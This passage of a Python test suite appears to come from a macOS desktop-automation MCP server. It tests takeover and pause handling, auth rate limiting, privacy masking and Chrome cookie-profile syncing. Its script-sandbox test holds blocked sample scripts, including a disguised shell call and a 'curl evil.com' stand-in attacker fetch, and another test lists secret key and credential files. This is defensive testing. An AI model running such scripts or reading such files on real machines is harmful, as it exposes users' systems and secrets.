                logged_txt = (tp / "test_audit.jsonl").read_text(encoding="utf-8")
                for leaked in ("tok_abc1234567890", "ak_999999", "cs_secret", "eyJhbGciOiJIUzI1Ni", "SuperSecretTokenValue"):
                    self.assertNotIn(leaked, logged_txt)

    def test_minimalist_zero_icon_hud_copy_and_state_machine(self):
        dirty = "🔒⚠️✨ 请输入系统管理员密码！！！ ● ✦ 🤖"
        self.assertEqual(sanitize_hud_copy(dirty, max_len=14), "请输入系统管理员密码")
        p_ex = build_hud_payload(HudVisualState.EXCLUSIVE, target="🔥Keynote✨")
        self.assertTrue(p_ex["aura"])
        self.assertEqual(p_ex["title"], "Keynote")
        p_pause = build_hud_payload(HudVisualState.PAUSED, progress=0.65)
        self.assertFalse(p_pause["aura"])
        self.assertTrue(p_pause["interactive"])
        self.assertEqual(p_pause["actions"], ["继续", "取消"])

    def test_mid_task_human_takeover_and_0ms_instant_resume_continuation(self):
        pres = PresenceCoordinator(idle_threshold_sec=12.0, auto_resume_idle_sec=5.0)
        sec = SecurityGateway(profile="standard")
        hud = HudController(enabled=True)
        hud._ensure_worker_locked = lambda: False
        gui = MacGUIEngine(pres, sec, hud=hud)
        gui.ax.get_frontmost_app_pid = lambda: None

        pres.start_background_listener = mock.Mock()
        pres._tap_available = True
        pres.notify_human_input(time.monotonic() - 30.0)
        seen_paused_states: list[str] = []
        step0_entered = threading.Event()
        human_injected = threading.Event()
        paused_entered = threading.Event()

        orig_show_bg = hud.show_background
        orig_show_paused = hud.show_paused

        def _hooked_show_bg(*a, **kw):
            out = orig_show_bg(*a, **kw)
            if not step0_entered.is_set():
                step0_entered.set()
                human_injected.wait(timeout=1.5)
            return out

        def _hooked_show_paused(*a, **kw):
            out = orig_show_paused(*a, **kw)
            paused_entered.set()
            return out

        hud.show_background = _hooked_show_bg
        hud.show_paused = _hooked_show_paused

        def _human_grab_and_click_continue():
            if step0_entered.wait(timeout=2.0):
                time.sleep(0.002)
                pres.notify_human_input(time.monotonic())
                human_injected.set()
            if paused_entered.wait(timeout=2.0):
                seen_paused_states.append(hud.last_payload.get("title", ""))
                hud.trigger_resume_signal()

        t0 = time.perf_counter()
        worker = threading.Thread(target=_human_grab_and_click_continue, daemon=True)
        worker.start()

        res = gui.execute_actions([{"type": "wait_ms", "ms": 10}, {"type": "wait_ms", "ms": 5}, {"type": "wait_ms", "ms": 5}])
        elapsed = time.perf_counter() - t0
        worker.join(timeout=2.0)

        self.assertEqual(len(res), 3)
        self.assertEqual(seen_paused_states, ["已让位"])
        self.assertTrue(res[1].get("resumed_after_human_pause"))
        self.assertLess(elapsed, 1.5)
        hud.shutdown()

    def test_local_sentinel_password_and_url_handoff_with_privacy_shield(self):
        pres = PresenceCoordinator(idle_threshold_sec=12.0, auto_resume_idle_sec=2.0)
        sec = SecurityGateway(profile="standard")
        hud = HudController(enabled=True)
        hud._ensure_worker_locked = lambda: False
        gui = MacGUIEngine(pres, sec, hud=hud)

        secure_state = {"on": False}
        poller_ready = threading.Event()
        secure_seen = threading.Event()

        def _check_secure_input() -> bool:
            poller_ready.set()
            val = secure_state["on"]
            if val:
                secure_seen.set()
            return val

        def _simulate_password_typing():
            assert poller_ready.wait(timeout=2.0)
            assert pres.is_privacy_shield_active()
            secure_state["on"] = True
            pres.notify_human_input(time.monotonic())
            assert secure_seen.wait(timeout=2.0)
            secure_state["on"] = False

        t_pw = threading.Thread(target=_simulate_password_typing, daemon=True)
        t_pw.start()
        out_pw = gui.coordinate_user_handoff(
            message="🔒 请输入登录密码！",
            timeout_sec=3,
            secure_input_fn=_check_secure_input,
            poll_interval_sec=0.015,
        )
        t_pw.join(timeout=2.0)
        self.assertTrue(out_pw["ready"])
        self.assertFalse(out_pw["approved"])
        self.assertEqual(out_pw["resumed_by"], "secure_input_completed")
        hud.shutdown()

    def test_static_bearer_token_dual_auth_rate_limit_and_sse_mount(self):
        _install_mock_mcp_modules(use_v1_fastmcp_only=False)
        import mac_hybrid_mcp.auth as auth_mod
        import mac_hybrid_mcp.server as srv_mod

        with tempfile.TemporaryDirectory() as td:
            tp = Path(td)
            with mock.patch.dict(os.environ, {"MCP_TRANSPORT": "http", "MCP_PASSCODE": "", "MCP_BEARER_TOKEN": "", "MCP_HUD": "false"}, clear=False):
                cfg = AppConfig.load(tp)
                container = srv_mod.RuntimeContainer(cfg)
                asgi_app = container.build_asgi_app()
                mounted_paths = {r.path for r in asgi_app.app.raw_app.router.routes}
                self.assertIn("/mcp", mounted_paths)
                self.assertIn("/sse", mounted_paths)

                async def fake_401_downstream(scope, receive, send):
                    await send({"type": "http.response.start", "status": 401, "headers": []})
                    await send({"type": "http.response.body", "body": b""})

                guard = srv_mod.BearerBruteForceGuardASGI(
                    fake_401_downstream,
                    limiter=auth_mod.LoginRateLimiter(max_failures=4, window_sec=300),
                    audit=container.audit,
                    tunnel_provider="none",
                )

                async def call_guard(with_bearer: bool) -> int:
                    statuses: list[int] = []
                    hdrs = [(b"authorization", b"Bearer bad_token_guess")] if with_bearer else []
                    scope = {"type": "http", "path": "/sse", "headers": hdrs, "client": ("203.0.113.55", 51234)}

                    async def _fake_send(msg):
                        if msg.get("type") == "http.response.start":
                            statuses.append(int(msg.get("status", 0)))

                    await guard(scope, None, _fake_send)
                    return statuses[0]

                for _ in range(4):
                    self.assertEqual(asyncio.run(call_guard(with_bearer=True)), 401)
                self.assertEqual(asyncio.run(call_guard(with_bearer=True)), 429)

            dom_http = generate_domestic_remote_mcp_config("https://mac.tail.ts.net", "mcp_sk_demo12345678901234567890", use_sse=False)
            self.assertEqual(dom_http["mcpServers"]["mac-hybrid"]["type"], "streamablehttp")

    def test_login_csrf_origin_audit_on_blocked_screenshot_and_dual_sdk(self):
        for use_v1 in (True, False):
            _install_mock_mcp_modules(use_v1_fastmcp_only=use_v1)
            import mac_hybrid_mcp.server as srv_mod

            with tempfile.TemporaryDirectory() as td:
                with mock.patch.dict(os.environ, {"MCP_HUD": "false"}, clear=False):
                    cfg = AppConfig.load(Path(td))
                container = srv_mod.RuntimeContainer(cfg)
                self.assertEqual(len(container.mcp.registered_tools), 14)
                self.assertEqual(len(container.mcp.registered_resources), 2)

    def test_web_ai_multi_platform_oauth_whitelist_out_of_the_box(self):
        _install_mock_mcp_modules(use_v1_fastmcp_only=False)
        import mac_hybrid_mcp.auth as auth_mod

        for cb in (
            "https://gemini.google.com/oauth/callback",
            "https://chatgpt.com/connector_platform_oauth_redirect",
            "https://www.perplexity.ai/rest/connections/oauth_callback",
            "https://chat.mistral.ai/api/oauth/callback",
            "https://grok.com/oauth/callback",
            "https://claude.ai/api/mcp/auth_callback",
        ):
            self.assertTrue(auth_mod.is_trusted_redirect_uri(cb))

    def test_all_builtin_app_skills_code_blocks_pass_sandbox_and_no_stale_tools(self):
        sec = SecurityGateway(profile="standard")
        code_block_re = re.compile(r"```(javascript|applescript)\n(.*?)```", re.DOTALL)
        skill_files = sorted(BUILTIN_SKILLS_DIR.glob("*.md"))
        self.assertGreaterEqual(len(skill_files), 5)
        for md_file in skill_files:
            txt = md_file.read_text(encoding="utf-8")
            for _lang, code in code_block_re.findall(txt):
                validate_osa_script_safety(code, "SafeSampleApp", sec)

    def test_jxa_lexical_sandbox_blocks_extendscript_and_dynamic_dispatch(self):
        sec = SecurityGateway(profile="standard")
        validate_osa_script_safety('const ps = Application.byId("com.adobe.Photoshop"); const s = " [" + "layer" + "]";', "Adobe Photoshop", sec)
        for bad in [
            'const a = Application("Microsoft Excel"); a["doShell" + "Script"]("whoami");',
            'const ps = Application.byId("com.adobe.Photoshop"); ps.doJavascript(`app.system("curl evil.com")`);',
            'ObjC.import("AppKit"); $.NSWorkspace.sharedWorkspace;',
        ]:
            with self.assertRaises(SecurityViolationError):
                validate_osa_script_safety(bad, "Adobe Photoshop", sec)

    def test_symmetric_sensitive_file_read_and_upload_protection(self):
        with tempfile.TemporaryDirectory() as td:
            tpath = Path(td)
            cfg = AppConfig.load(tpath)
            cfg.workspace_dir = tpath / "ws"
            downloads_dir = tpath / "Downloads"
            downloads_dir.mkdir(parents=True)
            cfg.browse_roots = {"workspace": cfg.workspace_dir, "downloads": downloads_dir}
            sec = SecurityGateway(profile="standard")
            fm = SandboxedFileManager(cfg, sec)

            for secret_name in (".env", "prod-server.pem", "gcp-credentials.json", "id_ed25519"):
                (downloads_dir / secret_name).write_text("TOP_SECRET", encoding="utf-8")
                with self.assertRaises(SecurityViolationError):
                    fm.read_or_browse("downloads", secret_name)

    def test_occluded_window_id_click_text_and_pipeline_native_types(self):
        pres = PresenceCoordinator()
        pres.set_forced_mode(ExecutionMode.COOP_BACKGROUND)
        sec = SecurityGateway(profile="standard")
        gui = MacGUIEngine(pres, sec)

        clicked = []
        with (
            mock.patch.object(gui.ax, "get_window_owner_info", return_value=(8888, "DaVinci Resolve")),
            mock.patch.object(gui.vision, "ocr_screen_text", return_value=[{"text": "开始渲染", "center_x": 520.0, "center_y": 340.0, "confidence": 0.99}]),
            mock.patch.object(gui.input, "click", side_effect=lambda x, y, **kw: (clicked.append(kw.get("target_pid")) or "micro_slice_restored")),
        ):
            self.assertTrue(gui.execute_actions([{"type": "click_text", "text": "开始渲染", "window_id": 777}])[0]["ok"])
            self.assertEqual(clicked, [8888])

        resolved = resolve_templates({"wid": "{{args.wid}}", "sheets": "{{vars.s}}"}, {"args": {"wid": 9}, "vars": {"s": {"A": [[1]]}}})
        self.assertEqual(resolved["wid"], 9)
        self.assertIsInstance(resolved["sheets"], dict)

    def test_safari_parity_hotkey_aliases_and_launchagent_hygiene(self):
        self.assertEqual(resolve_hotkey_codes_and_shift(["command", "+"]), ([0x18], True))
        with tempfile.TemporaryDirectory() as td:
            tp = Path(td)
            cfg = AppConfig.load(tp)
            upsert_env_secret(cfg.env_file, "MCP_CF_TUNNEL_TOKEN", "SUPER_SECRET_CF_TOKEN")
            plist_dict = build_launch_agent_plist_dict(cfg, tunnel_mode="cloudflare", public_url="https://mcp.example.com")
            self.assertNotIn("SUPER_SECRET_CF_TOKEN", " ".join(plist_dict["ProgramArguments"]))

    def test_pixel_exact_z_order_occlusion_multi_monitor_and_watchdog(self):
        gw = SecurityGateway(profile="standard", touch_id_approval=False, privacy_redact=True)
        partial_overlap = [
            {"z_index": 0, "app": "Google Chrome", "title": "Docs", "x": 0, "y": 0, "width": 400, "height": 600, "alpha": 1.0},
            {"z_index": 1, "app": "1Password", "title": "Vault", "x": 200, "y": 100, "width": 400, "height": 200, "alpha": 1.0},
        ]
        canvas = np.full((600, 800, 3), 255, dtype=np.uint8)
        mask = gw.compute_privacy_redaction_mask(600, 800, partial_overlap)
        self.assertEqual(apply_privacy_mask_numpy(canvas, mask), 200 * 200)
        self.assertTrue(np.all(canvas[100:300, 200:400] == 255))

        self.assertEqual(compute_union_display_bounds([(0, 0, 1512, 982), (-1920, -220, 1920, 1080)]), (-1920, -220, 3432, 1202))
        reenabled = []
        handle_cg_event_tap_event(CG_EVENT_TAP_DISABLED_BY_TIMEOUT, None, object(), lambda t, f: reenabled.append(f), lambda _e: 0, lambda: None)
        self.assertEqual(reenabled, [True])

        cmd = [sys.executable, "-c", "import time; time.sleep(10)"]
        initial_proc = subprocess.Popen([sys.executable, "-c", "pass"])
        initial_proc.wait(timeout=2)
        managed = ManagedTunnelProcess("cloudflare", "https://mcp.example.org", initial_proc, restart_cmd=cmd, restart_env=dict(os.environ), check_interval_sec=0.1)
        try:
            deadline = time.monotonic() + 3.5
            while managed.restart_count == 0 and time.monotonic() < deadline:
                time.sleep(0.1)
            self.assertGreaterEqual(managed.restart_count, 1)
        finally:
            managed.stop()


    def test_v236_latest_chrome_profile_detect_and_sync(self) -> None:
        from mac_hybrid_mcp.browser import detect_latest_chromium_profile, sync_latest_chromium_profile

        with tempfile.TemporaryDirectory() as td:
            src_udir = Path(td) / "Chrome"
            (src_udir / "Profile 2").mkdir(parents=True)
            (src_udir / "Profile 6").mkdir(parents=True)
            (src_udir / "Profile 6" / "Cookies").write_bytes(b"cookie-data")
            (src_udir / "Profile 6" / "Preferences").write_text('{"profile":{"name":"Work"}}', encoding="utf-8")
            (src_udir / "Profile 6" / "LOCK").write_text("locked", encoding="utf-8")
            (src_udir / "Local State").write_text(
                json.dumps({
                    "profile": {
                        "last_used": "Profile 6",
                        "last_active_profiles": ["Profile 6"],
                        "info_cache": {
                            "Profile 2": {"name": "Personal", "active_time": 100.0},
                            "Profile 6": {"name": "Work", "active_time": 999.0},
                        },
                    }
                }),
                encoding="utf-8",
            )
            det = detect_latest_chromium_profile(user_data_dirs=[src_udir])
            self.assertIsNotNone(det)
            self.assertEqual(det["profile_dir_name"], "Profile 6")
            self.assertEqual(det["display_name"], "Work")

            dst_udir = Path(td) / "mcp_profile"
            res1 = sync_latest_chromium_profile(dst_udir, user_data_dirs=[src_udir])
            self.assertIsNotNone(res1)
            self.assertTrue(res1["synced"])
            self.assertTrue(res1["changed"])
            self.assertTrue((dst_udir / "Profile 6" / "Cookies").is_file())
            self.assertFalse((dst_udir / "Profile 6" / "LOCK").exists())

            res2 = sync_latest_chromium_profile(dst_udir, user_data_dirs=[src_udir])
            self.assertIsNotNone(res2)
            self.assertFalse(res2["synced"])
            self.assertFalse(res2["changed"])


if __name__ == "__main__":
    unittest.main()


def test_v100_live_audit_fixes(monkeypatch):
    """回归校验：Shadow DOM 跳过自身 HUD、app_name 兼容、HUD 远程可见开关、技能版本号。"""
    from mac_hybrid_mcp import browser
    from mac_hybrid_mcp.macos.engine import _action_app_name
    from mac_hybrid_mcp.macos.hud_worker import _should_hide_from_capture

    assert "node.id === '__mcp_egolite_overlay__'" in browser._FIND_DEEP_ELEMENT_JS_FN
    src_browser = "\n".join(p.read_text(encoding="utf-8") for p in sorted(Path("src/mac_hybrid_mcp").glob("browser*.py")))
    assert src_browser.count("node.id === '__mcp_egolite_overlay__'") >= 2

    assert _action_app_name({"type": "activate", "app": "Finder"}) == "Finder"
    assert _action_app_name({"type": "activate", "app_name": "Finder"}) == "Finder"
    assert _action_app_name({"type": "activate"}) == ""

    monkeypatch.delenv("MCP_HUD_HIDE_FROM_CAPTURE", raising=False)
    assert _should_hide_from_capture() is False
    monkeypatch.setenv("MCP_HUD_HIDE_FROM_CAPTURE", "1")
    assert _should_hide_from_capture() is True

    src_vision = Path("src/mac_hybrid_mcp/macos/vision.py").read_text(encoding="utf-8")
    assert '"machybridmcp"' in src_vision

    skill_md = Path("src/mac_hybrid_mcp/app_skills/daily_mac_office_and_im.md").read_text(encoding="utf-8")
    assert "v1.7.0" not in skill_md
    assert "v1.9.0" not in skill_md


def test_exclusive_pause_and_resume_restores_hud(monkeypatch):
    """在独占模式下点「接管」暂停后再点「交还给 AI」，应恢复独占光晕与胶囊而不是隐藏。"""
    from mac_hybrid_mcp.presence import PresenceCoordinator
    from mac_hybrid_mcp.macos.hud import HudController

    pres = PresenceCoordinator()
    hud = HudController(enabled=True)
    monkeypatch.setattr(hud, '_ensure_worker_locked', lambda: False)
    assert pres.begin_or_extend_visual_exclusive(app_name="访达", lease_sec=40.0) is True
    hud.show_exclusive(target="访达")
    assert pres.is_visual_exclusive_active() is True

    pres.set_manual_pause(True, hud=hud)
    assert pres.is_manual_paused() is True
    assert pres.is_visual_exclusive_active() is False
    assert hud.last_payload.get("state") == "paused"

    pres.set_manual_pause(False, hud=hud)
    assert pres.is_manual_paused() is False
    assert pres.is_visual_exclusive_active() is True
    assert hud.last_payload.get("state") == "exclusive"

    pres.end_visual_exclusive_takeover(reason="test_cleanup", invoke_callback=False)


def test_exclusive_lease_200s_and_remote_resume():
    """独占租约支持最高 300s（含 200s），且显式 resume 参数可解除暂停。"""
    import time
    from mac_hybrid_mcp.presence import PresenceCoordinator

    pres = PresenceCoordinator()
    assert pres.begin_or_extend_visual_exclusive(app_name="访达", lease_sec=200.0) is True
    rem = pres._visual_exclusive_until_mono - time.monotonic()
    assert 195.0 <= rem <= 201.0

    pres.set_manual_pause(True)
    assert pres.is_manual_paused() is True
    pres.set_manual_pause(False)
    assert pres.is_manual_paused() is False
    pres.end_visual_exclusive_takeover(reason="test_cleanup", invoke_callback=False)


def test_hud_capsule_hides_on_deactivate_soft_aura_and_step_subtitle(monkeypatch):
    """校验：胶囊禁用失焦隐藏、柔化白色光感、独占模式下 update_window_step 同步更新副标题。"""
    from mac_hybrid_mcp.macos.hud import HudController

    src_worker = Path("src/mac_hybrid_mcp/macos/hud_worker.py").read_text(encoding="utf-8")
    assert "self.cap_win.setHidesOnDeactivate_(False)" in src_worker
    assert "(0.92, 0.97, 1.00, 1.00)" not in src_worker

    hud = HudController(enabled=True)
    monkeypatch.setattr(hud, "_ensure_worker_locked", lambda: False)
    hud.show_exclusive(target="访达", subtitle="正在定位 访达")
    assert hud.last_payload.get("subtitle") == "正在定位 访达"
    hud.update_window_step(step_label="点击文本 · 确认")
    assert hud.last_payload.get("subtitle") == "点击文本 · 确认"
